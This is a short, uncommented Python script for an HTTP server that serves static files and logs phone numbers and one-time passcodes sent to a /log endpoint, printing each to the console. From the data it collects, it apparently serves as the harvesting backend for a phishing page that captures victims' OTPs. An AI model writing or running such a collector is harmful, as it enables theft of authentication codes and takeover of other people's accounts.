from http.server import SimpleHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs

GREEN = "\033[92m"
RED = "\033[91m"
RESET = "\033[0m"

class Handler(SimpleHTTPRequestHandler):
    def end_headers(self):
        self.send_header("Content-Type", "text/html; charset=utf-8")
        super().end_headers()

    def do_GET(self):
        if self.path.startswith("/log"):
            query = parse_qs(urlparse(self.path).query)
            data_type = query.get("type", [""])[0]
            data = query.get("data", [""])[0]

            if data_type == "number":
                print(f"{GREEN}[NUMBER]{RESET} {RED}{data}{RESET}")
            elif data_type == "otp":
                print(f"{GREEN}[OTP]{RESET} {RED}{data}{RESET}")

            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"OK")
        else:
            super().do_GET()

HTTPServer(("0.0.0.0", 8080), Handler).serve_forever()
